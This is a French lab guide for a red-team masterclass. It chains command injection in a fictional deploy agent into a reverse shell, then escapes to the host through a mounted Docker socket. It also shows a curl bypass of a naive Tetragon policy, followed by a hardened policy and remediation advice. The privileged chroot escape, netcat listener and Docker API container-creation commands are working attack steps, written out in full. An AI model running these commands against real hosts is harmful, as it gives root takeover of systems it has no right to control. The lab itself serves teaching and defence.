# Lab défensif — Injection de commande → Container escape → Enforcement Tetragon

Lab pédagogique pour masterclass RedTeam : chaîne complète **RCE applicative → pivot
via socket Docker monté → escape vers l'hôte**, puis démonstration de l'enforcement
Tetragon, de son contournement naïf, et du vrai durcissement.

Cible fictive : **Northgate Deploy Agent**, un microservice interne de Northgate
Workspace (cf. lab CORS/CSRF) chargé de redéployer les conteneurs des projets.

⚠️ Environnement isolé uniquement (VM dédiée ou bac à sable réseau). Ce lab modifie
des conteneurs avec des privilèges élevés et peut donner un accès root réel à
l'hôte qui l'exécute.

## Prérequis

- Docker + Docker Compose
- Un noyau Linux ≥ 5.7 avec BTF activé (`ls /sys/kernel/btf/vmlinux`) pour les hooks LSM de Tetragon
- Tetragon (installation standalone — voir étape 5). Référez-vous à la documentation
  officielle [tetragon.io/docs](https://tetragon.io/docs) pour la méthode d'installation
  à jour sur votre distribution, les commandes ci-dessous sont indicatives.
- Une seconde machine (ou simplement un second terminal avec une IP différente) pour
  jouer le rôle de l'attaquant

## Architecture

```
┌─────────────────────┐        ┌──────────────────────────────┐
│   Attaquant          │  HTTP  │  Hôte Linux                   │
│   (exploit.sh, nc)   │───────▶│  ┌──────────────────────────┐ │
└─────────────────────┘        │  │ northgate-deploy-agent    │ │
                                │  │ (Node.js, port 4000)      │ │
                                │  │ /var/run/docker.sock ◀────┼─┼── monté depuis l'hôte
                                │  └──────────────────────────┘ │
                                │              │                │
                                │              ▼ (escape)        │
                                │        dockerd (hôte)          │
                                └────────────────────────────────┘
```

---

## Partie 1 — Exploitation (sans protection)

### Étape 1.1 — Démarrer le lab

```bash
cd container-escape-lab
docker compose up -d --build
curl http://localhost:4000/
# → "Northgate Deploy Agent — opérationnel"
```

### Étape 1.2 — Vérifier l'usage légitime

```bash
curl http://localhost:4000/api/diagnostics/ping?host=8.8.8.8
curl http://localhost:4000/api/containers   # liste via le socket Docker — fonctionnalité légitime de l'agent
```

### Étape 1.3 — Obtenir un reverse shell via l'injection de commande

Sur la machine attaquante, ouvrez un listener :
```bash
nc -lvnp 4444
```

Depuis la machine attaquante (ou le même hôte en modifiant l'IP) :
```bash
cd attacker
chmod +x exploit.sh
./exploit.sh <IP_de_l_agent> <IP_de_l_attaquant> 4444
```

Le listener `nc` doit recevoir un shell interactif dans le conteneur
`northgate-deploy-agent`.

### Étape 1.4 — Reconnaissance interne : découvrir le socket Docker

Depuis le reverse shell obtenu :
```bash
ls -la /var/run/docker.sock
# srw-rw---- 1 root root 0 ... /var/run/docker.sock   <-- présent et accessible
whoami        # souvent root dans le conteneur par défaut
id
```

### Étape 1.5 — Escape vers l'hôte via le CLI Docker

Toujours depuis le reverse shell (le binaire `docker` est présent dans l'image du lab) :
```bash
docker -H unix:///var/run/docker.sock run --rm -v /:/host --privileged -it alpine \
  chroot /host /bin/sh
```

Preuve d'impact — depuis ce nouveau shell, vous êtes désormais sur le **système de
fichiers de l'hôte**, pas celui du conteneur :
```bash
cat /etc/hostname     # affiche le hostname de l'hôte, pas celui du conteneur agent
ls /                  # structure de fichiers de l'hôte réel
```

➡️ **Prise de contrôle complète de l'hôte, depuis une simple injection de commande
dans un endpoint de diagnostic.**

---

## Partie 2 — Enforcement Tetragon (naïf, puis durci)

### Étape 2.1 — Nettoyer et relancer un environnement propre

```bash
docker compose down
docker compose up -d --build
```

### Étape 2.2 — Installer Tetragon en mode standalone

```bash
docker run --name tetragon --rm -d \
  --pid=host --cgroupns=host --privileged \
  -v /sys/kernel/btf:/var/lib/tetragon/btf:ro \
  -v /var/run/docker.sock:/var/run/docker.sock:ro \
  quay.io/cilium/tetragon:latest

# Suivre les événements en direct dans un terminal dédié :
docker exec -it tetragon tetra getevents -o compact
```

### Étape 2.3 — Déployer la policy NAÏVE

```bash
docker cp tetragon-policies/01-naive-block-docker-binary.yaml tetragon:/etc/tetragon/tetragon.tp.d/
docker exec tetragon tetra tracingpolicy add /etc/tetragon/tetragon.tp.d/01-naive-block-docker-binary.yaml
```

### Étape 2.4 — Rejouer l'attaque → elle doit échouer

Reprenez un reverse shell (étapes 1.3-1.4), puis :
```bash
docker -H unix:///var/run/docker.sock run --rm -v /:/host --privileged -it alpine chroot /host /bin/sh
# Killed   <-- le process "docker" est tué avant même de se connecter au socket
```

Dans le terminal `tetra getevents`, vous devez voir l'événement de kill sur le process `docker`.

**➡️ Démonstration pour l'audience : la policy fonctionne... en apparence.**

### Étape 2.5 — Contourner la policy naïve

Toujours depuis le reverse shell :
```bash
curl --unix-socket /var/run/docker.sock -X POST \
  http://localhost/containers/create \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine","Cmd":["chroot","/host","/bin/sh","-c","id > /host/tmp/pwned; cat /host/etc/hostname"],"HostConfig":{"Binds":["/:/host"],"Privileged":true}}'

# Récupérer l'ID retourné, puis démarrer le conteneur :
curl --unix-socket /var/run/docker.sock -X POST http://localhost/containers/<ID>/start
```

Vérifiez sur l'hôte :
```bash
cat /tmp/pwned   # la commande a bien été exécutée sur l'hôte
```

**➡️ Le contournement fonctionne : `curl` n'est pas `docker`, la policy ne voit rien.**
C'est le point pédagogique central de cette partie du lab.

### Étape 2.6 — Retirer la policy naïve, déployer la policy DURCIE

```bash
docker exec tetragon tetra tracingpolicy delete block-docker-binary-naive
docker cp tetragon-policies/02-hardened-block-socket-connect.yaml tetragon:/etc/tetragon/tetragon.tp.d/
docker exec tetragon tetra tracingpolicy add /etc/tetragon/tetragon.tp.d/02-hardened-block-socket-connect.yaml
```

> Avant de rejouer l'attaque, vérifiez dans `tetra getevents -o compact` qu'un simple
> `curl --unix-socket /var/run/docker.sock ...` légitime génère bien un événement avec
> le chemin `docker.sock` résolu en clair. Si le champ `sun_path` n'apparaît pas résolu
> correctement avec la version de Tetragon installée, ajustez le `type` de l'argument
> dans la policy (voir le commentaire dans le fichier YAML) avant de continuer.

### Étape 2.7 — Rejouer les DEUX méthodes d'attaque

```bash
# Méthode 1 : CLI Docker
docker -H unix:///var/run/docker.sock run --rm -v /:/host --privileged -it alpine chroot /host /bin/sh
# → bloqué

# Méthode 2 : curl direct (le contournement de la Partie 2.5)
curl --unix-socket /var/run/docker.sock -X POST http://localhost/containers/create ...
# → bloqué également
```

**➡️ Cette fois, les deux méthodes échouent : la policy cible le comportement
(connexion au socket), pas l'outil utilisé pour y parvenir.**

---

## Remédiation (au-delà de Tetragon)

Tetragon est une couche de défense en profondeur — la vraie correction reste
architecturale :

1. **Ne jamais monter `/var/run/docker.sock` dans un conteneur applicatif.** C'est la
   recommandation n°1, sans exception pour "ce n'est qu'un outil interne".
2. Si l'agent a réellement besoin de gérer des conteneurs, utiliser un **proxy de
   socket Docker à périmètre limité** (ex. `docker-socket-proxy` / `tecnativa/docker-socket-proxy`),
   qui n'expose que les routes API strictement nécessaires (ex. lecture seule sur
   `/containers/json`, jamais `/containers/create` avec `Privileged`).
3. Préférer une **API de déploiement dédiée** avec des permissions scoppées (ex. un
   webhook CI/CD avec un jeton limité à un projet) plutôt qu'un accès brut à l'API
   Docker complète.
4. Sur l'hôte : exécuter Docker en mode **rootless**, pour qu'un escape ne donne de
   toute façon pas un accès root réel.
5. Corriger la cause racine applicative : **toujours valider/échapper les entrées
   utilisateur** avant un appel shell — ici, une allowlist stricte sur le format d'une
   adresse IP/hostname aurait suffi à bloquer toute la chaîne dès l'étape 1.3.

## Pour la présentation

- Partie 1 (exploitation) : environ 10-12 minutes de démo live
- Partie 2.2 à 2.4 (policy naïve qui marche) : 5 minutes — insister sur le faux
  sentiment de sécurité
- Partie 2.5 (bypass) : 3-4 minutes — le moment "aha" de la masterclass
- Partie 2.6-2.7 (policy durcie) : 5 minutes — la vraie leçon : détection
  comportementale > détection par signature d'outil
